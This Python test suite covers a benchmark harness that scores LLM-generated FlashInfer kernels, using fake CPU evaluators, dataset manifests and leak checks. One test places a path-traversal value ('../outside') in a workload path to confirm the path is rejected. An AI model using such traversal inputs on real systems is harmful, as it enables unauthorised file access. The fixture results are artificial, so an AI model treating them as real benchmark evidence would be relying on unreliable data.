"""CPU contracts; fake evaluator outcomes are never GPU benchmark evidence."""

import copy
import hashlib
import json
import sys
from types import SimpleNamespace

import pytest

from alphadiana.analysis.flashinfer import report
from alphadiana.benchmarks.flashinfer_bench import FlashInferBenchmark, FlashInferScorer
from alphadiana.benchmarks.flashinfer_bench.benchmark import SYSTEM_PROMPT
from alphadiana.benchmarks.flashinfer_bench.scorer import (
    make_solution,
    summarize_traces,
)
from alphadiana.data_preprocess.flashinfer import (
    build_manifest,
    digest,
    inventory,
    read_manifest,
    select_definitions,
    verify_selected_blobs,
)
from alphadiana.harness.base import AgentResponse
from alphadiana.results.artifacts import Artifacts
from alphadiana.results.store import ResultStore
from alphadiana.workflows.config.experiment_config import ExperimentConfig

SOURCE = "def run(x):\n    return x + 42\n"


@pytest.fixture
def dataset(tmp_path):
    root = tmp_path / "dataset"
    (root / "definitions").mkdir(parents=True)
    (root / "workloads").mkdir()
    for index in range(12):
        name = f"kernel_{index:02}"
        definition = {
            "name": name,
            "op_type": f"op_{index % 3}",
            "axes": {"N": {"type": "var"}},
            "inputs": {"x": {"shape": ["N"], "dtype": "float32"}},
            "outputs": {"y": {"shape": ["N"], "dtype": "float32"}},
            "reference": SOURCE,
        }
        (root / "definitions" / f"{name}.json").write_text(
            json.dumps(definition), encoding="utf-8"
        )
        traces = [
            {
                "definition": name,
                "workload": {
                    "uuid": f"{name}_{n}",
                    "axes": {"N": n},
                    "inputs": {"x": {"type": "random"}},
                },
            }
            for n in (16, 32)
        ]
        (root / "workloads" / f"{name}.jsonl").write_text(
            "\n".join(json.dumps(t) for t in traces), encoding="utf-8"
        )
    # Invalid JSON here makes accidental loading of optimized solutions fail.
    (root / "solutions").mkdir()
    (root / "solutions" / "secret.json").write_text(
        "OPTIMIZED_SECRET", encoding="utf-8"
    )
    decisions = {
        f"kernel_{i:02}": {
            "status": "eligible",
            "reason": "CPU fixture only; not hardware qualification",
        }
        for i in range(12)
    }
    manifest = build_manifest(
        root,
        dataset_revision="fixture-v1",
        target_gpu="CPU test double",
        decisions=decisions,
    )
    path = tmp_path / "manifest.json"
    path.write_text(json.dumps(manifest), encoding="utf-8")
    return root, path, manifest


def tasks_for(dataset, stage="smoke10"):
    root, path, _ = dataset
    return FlashInferBenchmark().load_tasks(
        {"dataset_root": str(root), "manifest_path": str(path), "stage": stage}
    )


def evaluated(workloads, solution, status="PASSED"):
    traces = copy.deepcopy(workloads)
    for trace in traces:
        trace["solution"] = solution
        trace["evaluation"] = {
            "status": status,
            "log": "recorded evaluator fixture",
            "environment": {"hardware": "CPU fixture", "libs": {}},
            "timestamp": "2026-11-11T00:00:00Z",
        }
        if status == "PASSED":
            trace["evaluation"].update(
                correctness={"max_relative_error": 0, "max_absolute_error": 0},
                performance={
                    "latency_ms": 1,
                    "reference_latency_ms": 2,
                    "speedup_factor": 2,
                },
            )
        elif status == "INCORRECT_NUMERICAL":
            trace["evaluation"]["correctness"] = {
                "max_relative_error": 1,
                "max_absolute_error": 1,
            }
    return traces


class FakeRuntime:
    calls = 0

    def __init__(self, target):
        assert target == "CPU test double"

    def validate(self, definition, workloads):
        assert all(t["definition"] == definition["name"] for t in workloads)

    def evaluate(self, definition, workloads, solution, dataset_root):
        type(self).calls += 1
        return {
            "traces": evaluated(workloads, solution["name"]),
            "official_config": {"fixture": True},
            "compilation_time_sec": None,
        }


@pytest.fixture
def scorer(monkeypatch):
    from alphadiana.benchmarks.flashinfer_bench import runtime

    FakeRuntime.calls = 0
    monkeypatch.setattr(runtime, "OfficialRuntime", FakeRuntime)
    scorer = FlashInferScorer()
    scorer.setup({"allow_execution": True})
    return scorer


def test_inventory_complete_and_diverse_selection(dataset):
    root, path, manifest = dataset
    assert read_manifest(path, root) == manifest
    smoke = select_definitions(manifest, "smoke10")
    assert len(smoke) == len(set(smoke)) == 10
    assert {manifest["definitions"][n]["op_type"] for n in smoke[:3]} == {
        "op_0",
        "op_1",
        "op_2",
    }
    assert len(select_definitions(manifest, "full")) == 12
    assert sum(map(len, manifest["workloads"].values())) == 24
    assert "OPTIMIZED_SECRET" not in json.dumps(manifest)


def test_interface_order_is_part_of_digest():
    assert digest({"inputs": {"a": 1, "b": 2}}) != digest({"inputs": {"b": 2, "a": 1}})


@pytest.mark.parametrize("fails", [False, True])
@pytest.mark.parametrize("close_fails", [False, True])
def test_official_bridge_uses_pinned_api_and_closes_on_error(
    dataset, fails, close_fails, caplog
):
    from unittest.mock import Mock

    from alphadiana.benchmarks.flashinfer_bench.runtime import OfficialRuntime

    # Exercise the bridge, not a replacement benchmark implementation. The GPU
    # runtime and upstream schema installation still require real acceptance.
    runtime = OfficialRuntime.__new__(OfficialRuntime)
    runtime.environment = {"fixture": True}
    runtime.config = Mock()
    runtime.config.model_dump.return_value = {"fixture": True}
    runtime.config.resolve_eval_config.return_value.model_dump.return_value = {
        "fixture": True
    }
    runtime.Definition = runtime.Solution = runtime.Trace = SimpleNamespace(
        model_validate=lambda x: x
    )
    runtime.TraceSet = lambda **kwargs: SimpleNamespace(**kwargs)
    benchmark = Mock()
    definition = dataset[2]["definitions"]["kernel_00"]
    workloads = dataset[2]["workloads"]["kernel_00"]
    solution = make_solution(
        AgentResponse(answer=SOURCE, raw_output=SOURCE), "kernel_00", "triton"
    )
    if fails:
        benchmark.run_all.side_effect = RuntimeError("fixture failure")
    else:
        benchmark.run_all.return_value = SimpleNamespace(traces={"kernel_00": []})
    if close_fails:
        benchmark.close.side_effect = RuntimeError("fixture cleanup failure")
    runtime.Benchmark = Mock(return_value=benchmark)
    if fails or close_fails:
        expected = "fixture failure" if fails else "fixture cleanup failure"
        with pytest.raises(RuntimeError, match=expected):
            runtime.evaluate(definition, workloads, solution, str(dataset[0]))
    else:
        result = runtime.evaluate(definition, workloads, solution, str(dataset[0]))
        assert result["traces"] == [] and result["compilation_time_sec"] is None
    benchmark.run_all.assert_called_once_with(dump_traces=False, resume=False)
    benchmark.close.assert_called_once()
    if fails and close_fails:
        assert "fixture cleanup failure" in caplog.text
    trace_set = runtime.Benchmark.call_args.args[0]
    assert trace_set.root == dataset[0]
    assert list(trace_set.definitions) == ["kernel_00"]
    assert trace_set.solutions == {"kernel_00": [solution]}


def test_runtime_rejects_wrong_dependency_revision_before_cuda(monkeypatch):
    from alphadiana.benchmarks.flashinfer_bench import runtime

    monkeypatch.setattr(
        runtime,
        "distribution",
        lambda _: SimpleNamespace(
            read_text=lambda _: '{"vcs_info": {"commit_id": "wrong"}}'
        ),
    )
    with pytest.raises(RuntimeError, match="pinned VCS revision"):
        runtime.OfficialRuntime("any")


@pytest.mark.parametrize("status", ["unreviewed", "integration_gap"])
def test_unresolved_eligibility_cannot_silently_reduce_denominator(dataset, status):
    manifest = copy.deepcopy(dataset[2])
    manifest["eligibility"]["kernel_00"]["status"] = status
    with pytest.raises(ValueError, match="review incomplete"):
        select_definitions(manifest, "full")


def test_predeclared_hardware_exclusion(dataset):
    root, _, manifest = dataset
    decisions = copy.deepcopy(manifest["eligibility"])
    decisions["kernel_00"] = {
        "status": "excluded",
        "reason": "All workloads need unsupported hardware feature",
    }
    reviewed = build_manifest(
        root,
        dataset_revision="fixture-v1",
        target_gpu="CPU test double",
        decisions=decisions,
    )
    assert len(select_definitions(reviewed, "full")) == 11
    decisions["kernel_00"]["reason"] = ""
    with pytest.raises(ValueError, match="Invalid eligibility"):
        build_manifest(
            root,
            dataset_revision="fixture-v1",
            target_gpu="CPU test double",
            decisions=decisions,
        )


def test_dataset_gap_is_visible_without_blocking_supported_full_set(dataset):
    root, _, manifest = dataset
    path = root / "definitions/kernel_00.json"
    definition = json.loads(path.read_text())
    definition.pop("reference")
    path.write_text(json.dumps(definition))
    decisions = copy.deepcopy(manifest["eligibility"])
    with pytest.raises(ValueError, match="no reference"):
        build_manifest(
            root, dataset_revision="v", target_gpu="CPU", decisions=decisions
        )
    decisions["kernel_00"] = {
        "status": "dataset_gap",
        "reason": "Published reference absent",
    }
    reviewed = build_manifest(
        root, dataset_revision="v", target_gpu="CPU", decisions=decisions
    )
    assert len(reviewed["definitions"]) == 12
    assert len(select_definitions(reviewed, "smoke10")) == 10
    assert "kernel_00" not in select_definitions(reviewed, "smoke10")
    selected = select_definitions(reviewed, "full")
    assert selected == [f"kernel_{i:02}" for i in range(1, 12)]
    dataset[1].write_text(json.dumps(reviewed))
    results = root.parent / "full-fixture.jsonl"
    results.write_text("")
    output = report(results.parent, results.stem, dataset[1], "full")
    assert output["total_inventory_definitions"] == 12
    assert output["expected_definitions"] == 11
    assert output["recorded_definitions"] == 0
    assert output["inventory_status_counts"] == {"dataset_gap": 1, "eligible": 11}
    assert output["eligibility"]["kernel_00"] == decisions["kernel_00"]
    decisions["kernel_01"] = {"status": "dataset_gap", "reason": "Not a real gap"}
    with pytest.raises(ValueError, match="no observed dataset gap"):
        build_manifest(
            root, dataset_revision="v", target_gpu="CPU", decisions=decisions
        )


def test_pinned_remote_blob_inventory_does_not_admit_missing_or_changed_input(dataset):
    import hashlib

    root, _, manifest = dataset
    path = root / "workloads/kernel_00.jsonl"
    traces = [json.loads(line) for line in path.read_text().splitlines()]
    traces[0]["workload"]["inputs"]["x"] = {
        "type": "safetensors",
        "path": "blob/input.bin",
        "tensor_key": "x",
    }
    path.write_text("\n".join(map(json.dumps, traces)))
    hashes = {"blob/input.bin": hashlib.sha256(b"official bytes").hexdigest()}
    reviewed = build_manifest(
        root,
        dataset_revision="v",
        target_gpu="CPU",
        decisions=manifest["eligibility"],
        blob_digests=hashes,
    )
    assert reviewed["files"]["blob/input.bin"] == hashes["blob/input.bin"]
    with pytest.raises(FileNotFoundError):
        verify_selected_blobs(root, reviewed, ["kernel_00"])
    verify_selected_blobs(root, reviewed, ["kernel_01"])
    blob = root / "blob/input.bin"
    blob.parent.mkdir()
    blob.write_bytes(b"official bytes")
    verify_selected_blobs(root, reviewed, ["kernel_00"])
    blob.write_bytes(b"corrupted")
    with pytest.raises(ValueError, match="blob changed"):
        verify_selected_blobs(root, reviewed, ["kernel_00"])
    with pytest.raises(ValueError, match="digest mismatch"):
        inventory(root, hashes)


@pytest.mark.parametrize(
    "mutation", ["definition", "new_workload", "duplicate", "foreign", "evaluated"]
)
def test_changed_or_invalid_dataset_fails(dataset, mutation):
    root, path, _ = dataset
    target = root / "workloads/kernel_00.jsonl"
    first = json.loads(target.read_text(encoding="utf-8").splitlines()[0])
    if mutation == "definition":
        target = root / "definitions/kernel_00.json"
        definition = json.loads(target.read_text(encoding="utf-8"))
        definition["reference"] += "# changed"
        target.write_text(json.dumps(definition), encoding="utf-8")
    else:
        if mutation == "new_workload":
            first["workload"]["uuid"] = "new"
        elif mutation == "foreign":
            first["definition"] = "unknown"
        elif mutation == "evaluated":
            first["solution"] = "leaked"
        with target.open("a", encoding="utf-8") as stream:
            stream.write("\n" + json.dumps(first))
    with pytest.raises(ValueError):
        read_manifest(path, root)


def test_blob_hash_and_traversal(dataset):
    root, _, _ = dataset
    blob = root / "blob/tensor.bin"
    blob.parent.mkdir()
    blob.write_bytes(b"test tensor fixture")
    path = root / "workloads/kernel_00.jsonl"
    traces = [
        json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()
    ]
    traces[0]["workload"]["inputs"]["x"] = {
        "type": "safetensors",
        "path": "blob/tensor.bin",
        "tensor_key": "x",
    }
    path.write_text("\n".join(map(json.dumps, traces)), encoding="utf-8")
    before = inventory(root)["files"]["blob/tensor.bin"]
    blob.write_bytes(b"changed")
    assert inventory(root)["files"]["blob/tensor.bin"] != before
    traces[0]["workload"]["inputs"]["x"]["path"] = "../outside"
    path.write_text("\n".join(map(json.dumps, traces)), encoding="utf-8")
    with pytest.raises(ValueError, match="Unsafe dataset path"):
        inventory(root)


def test_projection_keeps_definition_but_hides_workloads_and_root(dataset):
    task = tasks_for(dataset)[0]
    public = FlashInferBenchmark().public_task(task)
    assert public.ground_truth is None and public.metadata == {}
    assert "def run" in public.problem
    assert "OPTIMIZED_SECRET" not in public.problem
    assert str(dataset[0]) not in public.problem
    assert "kernel_00_16" not in public.problem


def test_source_preserved_instead_of_direct_scalar_normalization():
    response = AgentResponse(answer="42", raw_output=f"```python\n{SOURCE}```")
    solution = make_solution(response, "kernel", "triton")
    assert solution["sources"][0]["content"] == SOURCE.rstrip()
    assert solution["spec"]["destination_passing_style"] is False


@pytest.mark.parametrize("fenced", [False, True], ids=["raw", "fenced"])
@pytest.mark.parametrize(
    "source",
    [
        "# Example marker: ```python\n" + SOURCE,
        '"""Example:\n```python\nrun(x)\n```\n"""\n' + SOURCE,
        'def run(x):\n    marker = "```"\n    return x + 42\n',
    ],
    ids=["comment", "docstring", "string"],
)
def test_backticks_inside_python_are_not_markdown_fences(
    dataset, scorer, source, fenced
):
    raw = f"```python\n{source}```" if fenced else source
    response = AgentResponse(answer=raw, raw_output=raw)
    score = scorer.score(tasks_for(dataset)[0], response)
    assert score.correct is True and FakeRuntime.calls == 1
    assert score.metadata["flashinfer"]["category"] == "scored"
    solution = json.loads(response.workspace_file_contents["flashinfer/solution.json"])
    assert solution["sources"][0]["content"] == source.rstrip()
    assert response.workspace_file_contents["flashinfer/main.py"] == source.rstrip()
    assert response.raw_output == raw


@pytest.mark.parametrize(
    "source",
    [
        "42",
        "def bad(",
        "Here is the answer:\n```python\ndef run(x): return x\n```",
        "```python\ndef run(x): return x\n```\n```python\nx=2\n```",
        "```python\ndef run(x): return x",
        "```python\ndef run(x): return x\n```\nExplanation follows.",
        'def run(:\n    marker = "```"\n',
    ],
)
def test_invalid_candidate_is_not_repaired(source):
    with pytest.raises(ValueError):
        make_solution(
            AgentResponse(answer=source, raw_output=source), "kernel", "triton"
        )


def test_reasoning_and_truncation_are_not_final_code():
    response = AgentResponse(
        answer=SOURCE,
        response_json={
            "choices": [{"message": {"content": "", "reasoning_content": SOURCE}}]
        },
    )
    with pytest.raises(ValueError, match="reasoning"):
        make_solution(response, "kernel", "triton")
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE, finish_reason="length")
    with pytest.raises(ValueError, match="truncated"):
        make_solution(response, "kernel", "triton")
    response = AgentResponse(answer=SOURCE, raw_output="I could not produce the code.")
    with pytest.raises(ValueError, match="Invalid Python"):
        make_solution(response, "kernel", "triton")


@pytest.mark.parametrize(
    "status,scorable,passed",
    [
        ("PASSED", True, True),
        ("INCORRECT_SHAPE", True, False),
        ("INCORRECT_DTYPE", True, False),
        ("INCORRECT_NUMERICAL", True, False),
        ("COMPILE_ERROR", False, False),
        ("RUNTIME_ERROR", False, False),
        ("TIMEOUT", False, False),
    ],
)
def test_official_outcome_accounting(dataset, status, scorable, passed):
    workloads = dataset[2]["workloads"]["kernel_00"]
    result = summarize_traces(
        "kernel_00", workloads, "candidate", evaluated(workloads, "candidate", status)
    )
    assert result["scorable"] is scorable
    assert result["definition_passed"] is passed


@pytest.mark.parametrize(
    "fault",
    [
        "missing",
        "duplicate",
        "foreign",
        "wrong_axes",
        "nan",
        "no_correctness",
        "zero_latency",
    ],
)
def test_invalid_traces_never_count_as_success(dataset, fault):
    workloads = dataset[2]["workloads"]["kernel_00"]
    traces = evaluated(workloads, "candidate")
    if fault == "missing":
        traces.pop()
    elif fault == "duplicate":
        traces.append(copy.deepcopy(traces[0]))
    elif fault == "foreign":
        traces[0]["solution"] = "someone_else"
    elif fault == "wrong_axes":
        traces[0]["workload"]["axes"]["N"] = 999
    elif fault == "nan":
        traces[0]["evaluation"]["performance"]["speedup_factor"] = float("nan")
    elif fault == "no_correctness":
        traces[0]["evaluation"].pop("correctness")
    else:
        traces[0]["evaluation"]["performance"]["latency_ms"] = 0
    assert (
        summarize_traces("kernel_00", workloads, "candidate", traces)["scorable"]
        is False
    )


def test_missing_runtime_fails_before_candidate_generation(dataset):
    scorer = FlashInferScorer()
    scorer.setup({})
    with pytest.raises(RuntimeError, match="allow_execution"):
        scorer.validate_task(tasks_for(dataset)[0])
    with pytest.raises(ValueError, match="cannot be overridden"):
        scorer.setup({"rtol": 1.0})


def test_persist_reopen_and_denominator_without_model_or_gpu(dataset, scorer, tmp_path):
    task = tasks_for(dataset)[0]
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE, wall_time_sec=3.0)
    score = scorer.score(task, response)
    assert score.correct is True and FakeRuntime.calls == 1
    assert (
        len(json.loads(response.workspace_file_contents["flashinfer/traces.json"])) == 2
    )
    store = ResultStore(
        str(tmp_path / "results"),
        "cpu-fixture",
        run_metadata={"benchmark_name": "flashinfer_bench"},
    )
    store.append(task, response, score)
    output = report(tmp_path / "results", "cpu-fixture", dataset[1], "smoke10")
    assert output["expected_definitions"] == 10
    assert output["recorded_definitions"] == 1
    assert output["definition_coverage"] == 0.1
    assert output["expected_workloads"] == 20
    assert output["performance_workloads"] == 2
    assert output["geomean_speedup_on_fully_passing_definitions"] == 2
    assert FakeRuntime.calls == 1  # Offline report did not re-evaluate.
    assert "flashinfer_bench" not in sys.modules
    assert list((tmp_path / "results").rglob("traces.json"))
    scorer.teardown()
    scorer.teardown()


@pytest.mark.parametrize(
    ("value", "label"),
    [(float("nan"), "NaN"), (float("inf"), "Infinity"), (-float("inf"), "-Infinity")],
)
def test_nonfinite_trace_evidence_survives_persistence(
    dataset, scorer, tmp_path, monkeypatch, value, label
):
    original = {}

    def evaluate(self, definition, workloads, solution, dataset_root):
        traces = evaluated(workloads, solution["name"])
        traces[0]["evaluation"]["performance"]["speedup_factor"] = value
        original["traces"] = traces
        return {
            "traces": traces,
            "official_config": {"fixture": True},
            "compilation_time_sec": None,
        }

    monkeypatch.setattr(FakeRuntime, "evaluate", evaluate)
    task = tasks_for(dataset)[0]
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    score = scorer.score(task, response)
    assert score.correct is None and score.score is None
    assert original["traces"][0]["evaluation"]["performance"]["speedup_factor"] is value

    store = ResultStore(
        str(tmp_path / "results"),
        "nonfinite",
        run_metadata={"benchmark_name": "flashinfer_bench"},
    )
    store.append(task, response, score)
    artifacts = Artifacts(tmp_path / "results" / "nonfinite.jsonl")
    (record,) = artifacts.records()
    traces = json.loads(artifacts.file(record, "flashinfer_traces").read_text())
    assert len(traces) == 2
    assert traces[0]["evaluation"]["performance"]["speedup_factor"] == label
    sidecar = artifacts.file(record, "flashinfer_traces.json.nonfinite")
    assert json.loads(sidecar.read_text()) == {
        "encoding": "ieee754_nonfinite_strings_v1",
        "values": [
            {"path": "$[0].evaluation.performance.speedup_factor", "value": label}
        ],
    }
    output = report(tmp_path / "results", "nonfinite", dataset[1], "smoke10")
    assert output["definition_coverage"] == 0
    assert output["performance_workloads"] == 0
    assert output["workload_statuses"]["INVALID_PASS_METRICS"] == 1


def test_finite_replacement_removes_nonfinite_artifact_metadata():
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    FlashInferScorer._save(response, "traces.json", [{"value": float("nan")}])
    FlashInferScorer._save(response, "traces.json", [{"value": 2.0}])
    assert json.loads(response.workspace_file_contents["flashinfer/traces.json"]) == [
        {"value": 2.0}
    ]
    assert (
        "flashinfer/traces.json.nonfinite.json" not in response.workspace_file_contents
    )
    assert "flashinfer_traces.json.nonfinite" not in response.artifact_manifest["files"]


def test_latest_failure_does_not_reuse_earlier_pass(dataset, scorer, tmp_path):
    task = tasks_for(dataset)[0]
    store = ResultStore(
        str(tmp_path),
        "retry-fixture",
        run_metadata={"benchmark_name": "flashinfer_bench"},
    )
    good = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    store.append(task, good, scorer.score(task, good))
    bad = AgentResponse(answer="not code", raw_output="not code")
    store.append(task, bad, scorer.score(task, bad))
    result = report(tmp_path, "retry-fixture", dataset[1], "smoke10")
    assert result["definition_coverage"] == 0
    assert result["performance_workloads"] == 0
    assert result["workload_categories"]["candidate_format_error"] == 2


def test_offline_reopen_detects_missing_trace_artifacts(dataset, scorer, tmp_path):
    task = tasks_for(dataset)[0]
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    store = ResultStore(
        str(tmp_path), "damaged", run_metadata={"benchmark_name": "flashinfer_bench"}
    )
    store.append(task, response, scorer.score(task, response))
    for path in tmp_path.rglob("traces.json"):
        path.unlink()
    with pytest.raises(FileNotFoundError):
        report(tmp_path, "damaged", dataset[1], "smoke10")


def test_offline_reopen_rejects_corrupt_jsonl(dataset, tmp_path):
    (tmp_path / "corrupt.jsonl").write_text("{broken", encoding="utf-8")
    with pytest.raises(ValueError, match="Invalid artifact record"):
        report(tmp_path, "corrupt", dataset[1], "smoke10")


def test_runtime_failure_keeps_solution_and_unscored_evidence(
    dataset, scorer, monkeypatch
):
    def fail(*args):
        raise RuntimeError("CUDA fixture initialization failure")

    monkeypatch.setattr(FakeRuntime, "evaluate", fail)
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    result = scorer.score(tasks_for(dataset)[0], response)
    assert result.correct is None and result.score is None
    assert "error" in result.metadata
    assert "flashinfer/solution.json" in response.workspace_file_contents
    assert (
        "CUDA fixture" in response.workspace_file_contents["flashinfer/evaluation.json"]
    )


def test_config_prevents_multisampling_or_retries():
    config = ExperimentConfig(
        agent_name="direct_llm",
        agent_version="1.0",
        benchmark_name="flashinfer_bench",
        scorer_name="flashinfer_bench",
        task_retries=0,
        agent_config={
            "model": "fixture-model",
            "max_tokens": 4096,
            "temperature": 0,
            "max_retries": 0,
            "system_prompt": SYSTEM_PROMPT,
        },
    )
    assert FlashInferBenchmark.validate_experiment_config(config) == []
    config.num_samples = 2
    config.task_retries = 1
    config.max_concurrent = 2
    assert len(FlashInferBenchmark.validate_experiment_config(config)) == 2
    config.num_samples = 1
    config.task_retries = 0
    config.max_concurrent = 10
    assert FlashInferBenchmark.validate_experiment_config(config) == []


def direct_client_fixture(requests):
    def create(**kwargs):
        requests.append(kwargs)
        return SimpleNamespace(
            choices=[
                SimpleNamespace(
                    message=SimpleNamespace(
                        content=f"```python\n{SOURCE}```", model_extra={}
                    ),
                    finish_reason="stop",
                    logprobs=None,
                )
            ],
            usage=None,
        )

    return SimpleNamespace(
        chat=SimpleNamespace(completions=SimpleNamespace(create=create))
    )


def test_direct_ten_task_cpu_roundtrip(dataset, scorer, tmp_path, monkeypatch):
    from alphadiana.harness.direct_llm.agent import DirectLLMAgent

    requests = []
    client = direct_client_fixture(requests)
    monkeypatch.setattr(DirectLLMAgent, "_build_client", lambda self: client)
    agent = DirectLLMAgent()
    agent.setup(
        {
            "model": "cpu-fixture",
            "max_tokens": 4096,
            "temperature": 0,
            "max_retries": 0,
            "stream": False,
            "capture_logprobs": False,
            "system_prompt": SYSTEM_PROMPT,
        }
    )
    store = ResultStore(
        str(tmp_path),
        "ten-fixtures",
        run_metadata={"benchmark_name": "flashinfer_bench"},
    )
    benchmark = FlashInferBenchmark()
    for task in tasks_for(dataset):
        scorer.validate_task(task)
        response = agent.solve(benchmark.public_task(task))
        store.append(task, response, scorer.score(task, response))
    summary = report(tmp_path, "ten-fixtures", dataset[1], "smoke10")
    assert len(requests) == FakeRuntime.calls == 10
    assert summary["definition_coverage"] == 1
    assert summary["expected_workloads"] == summary["performance_workloads"] == 20
    assert all(
        r["model"] == "cpu-fixture" and r["max_tokens"] == 4096 for r in requests
    )
    assert all(len(r["messages"]) == 2 for r in requests)
    assert all("OPTIMIZED_SECRET" not in json.dumps(r) for r in requests)


@pytest.mark.skipif(
    sys.platform == "win32", reason="Core FileLease requires POSIX flock"
)
@pytest.mark.parametrize("allow_execution", [False, True])
def test_public_runner_preflight_and_resume(
    dataset, scorer, tmp_path, monkeypatch, allow_execution
):
    import alphadiana as diana
    from alphadiana.harness.direct_llm.agent import DirectLLMAgent

    # Only model and official CUDA runtime boundaries are doubles. Exercise the
    # real factories, configuration validation, FileLease, Runner and persistence.
    requests = []
    client = direct_client_fixture(requests)
    monkeypatch.setattr(DirectLLMAgent, "_build_client", lambda self: client)
    execution = diana.runner(
        output_dir=str(tmp_path / "public-results"),
        run_id="public-cpu-fixtures",
        task_retries=0,
        num_samples=1,
        max_concurrent=1,
    )
    components = {
        "agent": diana.agent(
            "direct_llm",
            version="1.0",
            model="cpu-fixture",
            api_base="https://cpu-fixture.invalid/v1",
            max_tokens=4096,
            temperature=0,
            max_retries=0,
            stream=False,
            capture_logprobs=False,
            system_prompt=SYSTEM_PROMPT,
        ),
        "data": diana.dataset(
            "flashinfer_bench",
            dataset_root=str(dataset[0]),
            manifest_path=str(dataset[1]),
            stage="smoke10",
        ),
        "scorer": diana.scorer.create(
            "flashinfer_bench", allow_execution=allow_execution
        ),
    }
    if not allow_execution:
        with pytest.raises(RuntimeError, match="Enable allow_execution"):
            execution.compute(**components)
        assert requests == [] and FakeRuntime.calls == 0
        return

    artifacts = execution.compute(**components)
    saved = artifacts.path.read_bytes()
    rows = artifacts.records()
    assert len(rows) == len(requests) == FakeRuntime.calls == 10
    assert all(row["correct"] is True for row in rows)
    execution.compute(**components)
    assert artifacts.path.read_bytes() == saved
    assert len(requests) == FakeRuntime.calls == 10
    summary = report(
        tmp_path / "public-results", "public-cpu-fixtures", dataset[1], "smoke10"
    )
    assert summary["definition_coverage"] == 1
    assert summary["expected_workloads"] == summary["performance_workloads"] == 20
    assert all("OPTIMIZED_SECRET" not in json.dumps(r) for r in requests)


def test_prepared_data_lazy_exports_retain_core_ownership():
    from alphadiana import data_preprocess
    from alphadiana.data_preprocess.core import PreparedExample, canonical_json

    assert data_preprocess.PreparedExample is PreparedExample
    assert data_preprocess.canonical_json is canonical_json
    assert "read_manifest" in dir(data_preprocess)
    with pytest.raises(AttributeError):
        _ = data_preprocess.not_a_public_export


def test_example_recipe_freezes_resolved_settings_without_credentials(monkeypatch):
    from examples.flashinfer_direct import recipe

    config = ExperimentConfig(
        agent_name="direct_llm",
        agent_version="1.0",
        benchmark_name="flashinfer_bench",
        scorer_name="flashinfer_bench",
        task_retries=0,
        agent_config={
            "model": "pinned",
            "max_tokens": 4096,
            "temperature": 0,
            "max_retries": 0,
            "system_prompt": SYSTEM_PROMPT,
            "api_key": "SECRET",
            "api_base": "https://private.example",
        },
    )
    execution, components = recipe(config, "weights-sha")
    frozen = execution.configuration(**components)
    protocol = frozen.metadata["flashinfer_protocol"]
    assert protocol["model_revision"] == "weights-sha"
    assert protocol["generation"]["max_tokens"] == 4096
    assert "SECRET" not in json.dumps(protocol) and "private.example" not in json.dumps(
        protocol
    )
    assert FlashInferBenchmark.validate_experiment_config(frozen) == []


def test_example_recipe_preserves_explicit_runner_settings():
    from examples.flashinfer_direct import recipe

    options = {
        "redo_all": True,
        "sandbox_retries": 4,
        "task_retry_on_recoverable_only": True,
        "strict_isolation": True,
        "metrics": [{"name": "latency", "config": {"unit": "seconds"}}],
    }
    config = ExperimentConfig(
        agent_name="direct_llm",
        agent_version="1.0",
        benchmark_name="flashinfer_bench",
        scorer_name="flashinfer_bench",
        task_retries=0,
        **options,
    )
    execution, components = recipe(config, "weights-sha")
    frozen = execution.configuration(**components)
    assert {name: getattr(frozen, name) for name in options} == options


@pytest.mark.parametrize(
    "fault", ["status", "solution", "workload", "speedup", "score"]
)
def test_offline_reopen_reconciles_trace_contents(dataset, scorer, tmp_path, fault):
    task = tasks_for(dataset)[0]
    response = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    store = ResultStore(
        str(tmp_path), "conflict", run_metadata={"benchmark_name": "flashinfer_bench"}
    )
    store.append(task, response, scorer.score(task, response))
    artifacts = Artifacts(tmp_path / "conflict.jsonl")
    if fault == "score":
        path = artifacts.path
        record = json.loads(path.read_text())
        record["correct"], record["score"] = False, 0
        path.write_text(json.dumps(record) + "\n")
    else:
        (record,) = artifacts.records()
        path = artifacts.file(record, "flashinfer_traces")
        assert path is not None
        traces = json.loads(path.read_text())
        if fault == "status":
            traces[0]["evaluation"]["status"] = "INCORRECT_NUMERICAL"
        elif fault == "solution":
            traces[0]["solution"] = "foreign_candidate"
        elif fault == "workload":
            traces[0]["workload"]["axes"]["N"] = 999
        else:
            traces[0]["evaluation"]["performance"]["speedup_factor"] = 100
        path.write_text(json.dumps(traces))
    with pytest.raises(ValueError, match="Official traces differ"):
        report(tmp_path, "conflict", dataset[1], "smoke10")


@pytest.fixture
def reusable_smoke(dataset, scorer, tmp_path, monkeypatch):
    from alphadiana.harness.direct_llm.agent import DirectLLMAgent
    from examples.flashinfer_direct import recipe

    requests = []
    client = direct_client_fixture(requests)
    create = client.chat.completions.create

    def with_failed_candidate(**kwargs):
        response = create(**kwargs)
        if len(requests) == 1:
            response.choices[0].message.content = "No source produced."
        return response

    client.chat.completions.create = with_failed_candidate
    monkeypatch.setattr(DirectLLMAgent, "_build_client", lambda self: client)
    config = ExperimentConfig(
        run_id="smoke",
        output_dir=str(tmp_path / "results"),
        agent_name="direct_llm",
        agent_version="1.0",
        benchmark_name="flashinfer_bench",
        scorer_name="flashinfer_bench",
        max_concurrent=1,
        num_samples=1,
        task_retries=0,
        agent_config={
            "model": "cpu-fixture",
            "max_tokens": 4096,
            "temperature": 0,
            "api_base": "https://cpu-fixture.invalid/v1",
            "max_retries": 0,
            "system_prompt": SYSTEM_PROMPT,
            "stream": False,
            "capture_logprobs": False,
        },
        benchmark_config={
            "dataset_root": str(dataset[0]),
            "manifest_path": str(dataset[1]),
            "stage": "smoke10",
        },
        scorer_config={"allow_execution": True},
    )
    execution, components = recipe(config, "weights-sha")
    original = execution.compute(**components)
    config.run_id = "full"
    config.benchmark_config["stage"] = "full"
    return config, original, requests


def test_full_reuses_smoke_zeros_and_resumes_without_regeneration(
    dataset, reusable_smoke
):
    from alphadiana.workflows.flashinfer import prepare_full_run
    from examples.flashinfer_direct import recipe

    config, original, requests = reusable_smoke
    original_bytes = original.path.read_bytes()
    execution, components = recipe(config, "weights-sha")
    frozen = execution.configuration(**components)
